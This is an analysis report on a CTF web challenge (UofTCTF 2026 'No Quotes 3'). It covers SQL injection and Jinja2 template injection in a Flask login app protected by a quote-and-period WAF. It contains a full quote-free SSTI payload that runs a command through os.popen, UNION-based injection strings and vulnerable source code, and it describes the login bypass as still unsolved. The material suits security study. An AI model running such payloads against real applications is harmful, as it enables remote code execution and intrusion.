# No Quotes 3 - Analysis Report

**Challenge:** UofTCTF 2026 - Web
**Target:** `https://no-quotes-3-ee6969ca0bfbd43a.chals.uoftctf.org/`
**Flag Format:** `uotctf{printable_string_here}`
**Last Updated:** 2026-01-09

---

## Table of Contents

1. [Executive Summary](#executive-summary)
2. [Known Facts and Verified Behaviors](#known-facts-and-verified-behaviors)
3. [Observed Artifacts and Evidence](#observed-artifacts-and-evidence)
4. [Techniques Attempted](#techniques-attempted)
5. [Invalid Hypotheses and Misdirections](#invalid-hypotheses-and-misdirections)
6. [Remaining Uncertainties](#remaining-uncertainties)
7. [Prioritized Next Steps](#prioritized-next-steps)
8. [Appendix: Key Code Snippets](#appendix-key-code-snippets)

---

## Executive Summary

### Challenge Overview
A Flask web application with SQL injection and SSTI vulnerabilities, protected by a WAF that blocks quotes (`'`, `"`) and periods (`.`). The goal is to execute `/readflag` to obtain the flag.

### Current Status

| Component | Status | Notes |
|-----------|--------|-------|
| SSTI Payload | ✅ Complete | 629 chars, no quotes/periods, tested locally |
| SQL Injection | ✅ Working | UNION SELECT returns custom values |
| Username Check | ✅ Bypassable | `username == row[0]` can be satisfied |
| Password Hash Check | ❌ **BLOCKED** | Quine problem: `H = sha256(prefix + H + suffix)` |

### Blocking Issue
The password hash verification creates a self-referential equation that has no known solution for SHA256. All standard bypass techniques have been exhausted.

---

## Known Facts and Verified Behaviors

### Application Architecture

```
┌─────────────────────────────────────────────────────────────┐
│                      Flask Application                       │
├─────────────────────────────────────────────────────────────┤
│  Routes:                                                     │
│    GET  /        → Redirect to /login                       │
│    GET  /login   → Login form                               │
│    POST /login   → Authentication logic                     │
│    GET  /home    → Protected page with SSTI                 │
│    POST /logout  → Clear session                            │
├─────────────────────────────────────────────────────────────┤
│  Database: MySQL (PyMySQL)                                  │
│  Session: Flask signed cookies (random 24-byte key)         │
│  WAF: Blocks ', ", . characters                             │
└─────────────────────────────────────────────────────────────┘
```

### Verified Behaviors

1. **WAF Behavior**
   - Checks both `username` and `password` fields
   - Returns "No quotes or periods allowed!" on violation
   - Case-sensitive, exact character match
   - Does NOT block: `{`, `}`, `%`, `|`, `~`, `[`, `]`, `(`, `)`, `;`, `-`, `#`

2. **Database Configuration**
   - PyMySQL with default settings (no multi-statement support)
   - Table: `users(id, username, password)`
   - Known user: `test` (password stored as hash, NOT plaintext)
   - Confirmed: `test:test` login **WORKS** on live server

3. **Authentication Logic**
   ```python
   # Two checks must BOTH pass:
   if not username == row[0] or not sha256(password).hexdigest() == row[1]:
       return "Invalid credentials"
   session["user"] = row[0]  # Note: row[0], not username!
   ```

4. **SSTI Trigger**
   - Location: `/home` route
   - Requires: Valid session with `session["user"]` set
   - Vulnerable pattern: `render_template_string(template % session["user"])`
   - Trigger URL: `/home?b=1` (provides 'b' character via request.args)

5. **Character Extraction (Verified)**
   ```
   lipsum|string = "<function generate_lorem_ipsum at 0x...>"

   Index → Character:
   0:<  1:f  2:u  3:n  4:c  5:t  6:i  7:o  8:n  9:(space)
   10:g 11:e 12:n 13:e 14:r 15:a 16:t 17:e 18:_ 19:l
   20:o 21:r 22:e 23:m 24:_ 25:i 26:p 27:s 28:u 29:m

   dict|string = "<class 'dict'>"
   Index 8 → 'd'
   ```

---

## Observed Artifacts and Evidence

### Server Response Patterns

| Request Type | Response | Meaning |
|--------------|----------|---------|
| Valid login (test:test) | 302 → /home | Authentication successful |
| Invalid credentials | 200 + "Invalid credentials" | Auth failed (username or hash mismatch) |
| WAF triggered | 200 + "No quotes or periods" | Blocked characters detected |
| SQL error | 200 + "Invalid credentials" | MySQLError caught, generic message |

### SQL Injection Evidence

**Confirmed working injection structure:**
```sql
-- Original query:
SELECT username, password FROM users
WHERE username = ('{username}') AND password = ('{password}')

-- Injected (password field):
) UNION SELECT 0x{hex_payload}, 0x{hex_hash}-- -

-- Result query:
SELECT username, password FROM users
WHERE username = ('SSTI') AND password = ('')
UNION SELECT 0x{hex_payload}, 0x{hex_hash}-- -')
```

**Verification:**
- Server accepts injection syntax (no SQL errors)
- Returns "Invalid credentials" (not WAF block)
- Confirms injection executes but fails auth check

### SSTI Payload (Verified Locally)

```jinja2
{%set p=lipsum|string%}{%set d=dict|string%}{%set u=p[18]%}{%set ar=p[15]~p[14]~p[10]~p[27]%}{%set it=p[6]~p[5]~p[11]~p[23]~p[27]%}{%set ritems=(request|attr(ar)|attr(it)()|list)%}{%set b=ritems[0][0]%}{%set gl=u~u~p[10]~p[19]~p[7]~b~p[15]~p[19]~p[27]~u~u%}{%set gi=u~u~p[10]~p[11]~p[5]~p[6]~p[5]~p[11]~p[23]~u~u%}{%set os=p[7]~p[27]%}{%set fi=u~u~p[1]~p[6]~p[19]~p[11]~u~u%}{%set po=p[26]~p[7]~p[26]~p[11]~p[3]%}{%set re=p[14]~p[11]~p[15]~d[8]%}{%set rf=p[14]~p[11]~p[15]~d[8]~p[1]~p[19]~p[15]~p[10]%}{%set sl=(lipsum|attr(gl)|attr(gi)(os)|attr(fi))[0]%}{%set cmd=sl~rf%}{{lipsum|attr(gl)|attr(gi)(os)|attr(po)(cmd)|attr(re)()}}
```

**Payload breakdown:**
| Variable | Builds | Value |
|----------|--------|-------|
| `p` | lipsum string | `<function generate_lorem_ipsum...>` |
| `d` | dict string | `<class 'dict'>` |
| `u` | underscore | `_` |
| `ar` | "args" | `a~r~g~s` |
| `it` | "items" | `i~t~e~m~s` |
| `b` | letter b | From `request.args` |
| `gl` | `__globals__` | `__globals__` |
| `gi` | `__getitem__` | `__getitem__` |
| `os` | "os" | `o~s` |
| `fi` | `__file__` | `__file__` |
| `po` | "popen" | `p~o~p~e~n` |
| `re` | "read" | `r~e~a~d` |
| `rf` | "readflag" | `r~e~a~d~f~l~a~g` |
| `sl` | slash | `/` from `os.__file__[0]` |
| `cmd` | command | `/readflag` |

---

## Techniques Attempted

### Category 1: SQL Injection Variants

| Technique | Payload Pattern | Result | Why It Failed |
|-----------|----------------|--------|---------------|
| Basic UNION | `UNION SELECT 0x{ssti}, 0x{hash}` | ❌ | Hash mismatch |
| CONVERT string | `CONVERT(0x... USING utf8)` | ❌ | Type fixed, value mismatch |
| CAST AS CHAR | `CAST(0x... AS CHAR)` | ❌ | Same as above |
| Subquery for hash | `(SELECT password FROM users)` | ❌ | Returns different hash |
| MySQL SHA2() | `SHA2(0x..., 256)` | ❌ | Still quine problem |
| GROUP_CONCAT | Aggregate password | ❌ | Hash mismatch |
| NULL value | `UNION SELECT ..., NULL` | ❌ | `sha256() == None` is False |
| Empty string | `0x` (empty hex) | ❌ | Hash mismatch |
| Integer value | `0` or `TRUE` | ❌ | Type/value mismatch |
| BINARY keyword | `BINARY 0x...` | ❌ | No effect |
| ORDER BY control | Force row order | ❌ | Doesn't solve hash |
| Variable assignment | `@h:=SHA2(...)` | ❌ | Can't reference input |

### Category 2: Hash Bypass Attempts

| Technique | Approach | Result | Why It Failed |
|-----------|----------|--------|---------------|
| Fixed-point iteration | Iterate `h = sha256(prefix+h+suffix)` | ❌ | No convergence (avalanche) |
| Partial match | Match first N chars | ❌ | Full 64-char match required |
| Brute force | Random hashes | ❌ | 2^256 space, infeasible |
| Type confusion | bytes vs str | ❌ | CONVERT fixes type |
| Empty password | `sha256('')` | ❌ | Injection must be non-empty |
| Known password | Use `sha256('test')` | ❌ | Injection ≠ "test" |

### Category 3: Alternative Attack Vectors

| Technique | Approach | Result | Why It Failed |
|-----------|----------|--------|---------------|
| Session forgery | Craft signed cookie | ❌ | Secret key unknown |
| Secret key leak | Find in errors/debug | ❌ | Debug=False, no leak |
| Stacked queries | INSERT new user | ❌ | PyMySQL blocks multi-stmt |
| Backdoor password | Common passwords | ❌ | Only `test` user exists |
| Username injection | Inject via username field | ❌ | `username ≠ row[0]` |
| NULL byte truncation | `\x00` prefix | ❌ | No truncation observed |
| Unicode smuggling | Fancy quotes | ❌ | Not SQL delimiters |

### Category 4: Error/Timing Attacks

| Technique | Approach | Result | Notes |
|-----------|----------|--------|-------|
| SLEEP-based | Verify injection works | ✓ (partial) | Confirms SQL injection |
| Error extraction | EXTRACTVALUE/UPDATEXML | ❌ | Errors caught, generic msg |
| Timing side-channel | Measure response time | N/A | Doesn't help bypass auth |

---

## Invalid Hypotheses and Misdirections

### Hypothesis 1: "Type confusion will bypass comparison"
**Belief:** If `row[1]` is bytes and `sha256().hexdigest()` is str, comparison might behave unexpectedly.
**Reality:** Python's `==` returns `False` for different types. Using `CONVERT` ensures string type but doesn't change the VALUE mismatch.

### Hypothesis 2: "Subquery avoids embedding hash in password"
**Belief:** Using `(SELECT password FROM users)` means password doesn't contain the hash.
**Reality:** True, but `sha256(our_injection) ≠ sha256('test')` because they're different strings. We'd need `injection == 'test'` which isn't possible.

### Hypothesis 3: "MySQL SHA2() can compute our hash dynamically"
**Belief:** Have MySQL compute `SHA2(our_password_hex, 256)` as row[1].
**Reality:** The password hex must contain the SHA2 call itself, creating the same quine: `sha256(prefix + SHA2(...) + suffix) ≠ SHA2(...)`.

### Hypothesis 4: "session['user'] = username means we control session"
**Belief:** If we pass auth, session gets our username.
**Reality:** Code says `session["user"] = row[0]`, not `username`. We control row[0] via UNION, but must pass auth first.

### Hypothesis 5: "Database stores plaintext passwords"
**Belief:** Source shows `INSERT ('test', 'test')` so password = 'test' plaintext.
**Reality:** `test:test` login WORKS on live server, proving `sha256('test') == row[1]`. Deployed version must store hashes.

### Hypothesis 6: "OR 1=1 can return test user's row"
**Belief:** Using OR to include test user's row gives us valid hash.
**Reality:** We'd need `sha256(injection) == sha256('test')`, requiring `injection == 'test'`. Impossible with injection syntax.

---

## Remaining Uncertainties

### High Priority

1. **Is there a backdoor?**
   - Challenge hints: "Go Go Squid!", "6'7" tall programmer"
   - Possible hidden user or special password not found

2. **Is the quine solvable with a technique I don't know?**
   - SQL quine patterns from CTF writeups?
   - Some MySQL-specific function that self-references?

3. **Is there an alternative path to set session?**
   - Some Flask/Werkzeug vulnerability?
   - Debug endpoint or development artifact?

### Medium Priority

4. **Does PyMySQL have encoding quirks?**
   - Binary vs string handling edge cases
   - Charset/collation interactions

5. **Are there other users in the database?**
   - Only `test` confirmed, but could be more
   - Might have a user with password = sha256(some_injection)

6. **Is there timing/race condition potential?**
   - Between check and session assignment?
   - Unlikely but not tested exhaustively

### Low Priority

7. **Source code authenticity**
   - Is provided source identical to deployed?
   - Could be modified for challenge

8. **Infrastructure vulnerabilities**
   - Container escape (very unlikely for web CTF)
   - Shared hosting issues

---

## Prioritized Next Steps

### Immediate (Before Server Expires)

1. **[ ] Search for SQL quine techniques**
   - Research: "SQL injection hash quine", "CTF self-referential hash"
   - Check CTF writeup databases for similar challenges

2. **[ ] Test challenge-specific backdoors**
   - Try passwords related to hints: "squid", "GoGoSquid", "67", etc.
   - Test with SSTI payload as password (reverse logic)

3. **[ ] Enumerate users**
   - Use SQL injection to count/list users
   - `UNION SELECT COUNT(*), 2 FROM users`

### Short-term (After Research)

4. **[ ] Investigate MySQL quine patterns**
   - PREPARE/EXECUTE within SELECT (if possible)
   - User-defined variables with self-reference

5. **[ ] Check for Flask session vulnerabilities**
   - Known CVEs in Flask/Werkzeug versions
   - Session fixation or manipulation

6. **[ ] Test alternative hash representations**
   - Different encodings: base64, raw binary
   - Truncated hashes if comparison is weak

### Long-term (If Challenge Persists)

7. **[ ] Parallel hash computation**
   - GPU-accelerated search for partial collisions
   - Birthday attack on first N bits

8. **[ ] Community consultation**
   - CTF Discord/forums for hints
   - Check if challenge has known solution

---

## Appendix: Key Code Snippets

### A1: Vulnerable Login Handler (app.py:62-108)

```python
@app.post("/login")
def login():
    username = request.form.get("username", "")
    password = request.form.get("password", "")

    if waf(username) or waf(password):
        return render_template("login.html", error="No quotes or periods allowed!")

    query = (
        "SELECT username, password FROM users "
        f"WHERE username = ('{username}') AND password = ('{password}')"
    )

    try:
        conn = get_db_connection()
        with conn.cursor() as cur:
            cur.execute(query)
            row = cursor.fetchone()
    except pymysql.MySQLError:
        return render_template("login.html", error="Invalid credentials.")

    if not row:
        return render_template("login.html", error="Invalid credentials.")

    # THE CRITICAL CHECK:
    if not username == row[0] or not hashlib.sha256(password.encode()).hexdigest() == row[1]:
        return render_template("login.html", error="Invalid credentials.")

    session["user"] = row[0]
    return redirect(url_for("home"))
```

### A2: SSTI Vulnerable Endpoint (app.py:111-115)

```python
@app.get("/home")
def home():
    if not session.get("user"):
        return redirect(url_for("index"))
    return render_template_string(open("templates/home.html").read() % session["user"])
```

### A3: WAF Implementation (app.py:52-54)

```python
def waf(value: str) -> bool:
    blacklist = ["'", '"', "."]
    return any(char in value for char in blacklist)
```

### A4: The Quine Equation

```
Given:
  prefix = ") UNION SELECT 0x{ssti_hex}, 0x"
  suffix = "-- -"
  password = prefix + H + suffix

Requirement:
  H = sha256(password).hexdigest()
  H = sha256(prefix + H + suffix).hexdigest()

This is a fixed-point equation for SHA256.
No solutions are known.
Probability of random solution: 2^(-256) ≈ 0
```

---

## Files Reference

| File | Purpose |
|------|---------|
| `src/app.py` | Challenge source code |
| `exploit.py` | Main exploit script |
| `final_exploit.py` | Final exploit with quine search |
| `test_ssti.py` - `test_ssti4.py` | SSTI payload development |
| `solve_quine.py` | Quine analysis |
| `test_server.py` | Live server testing |
| `SOLUTION.md` | Solution documentation |
| `analysis.md` | This file |

---

*End of Analysis Report*
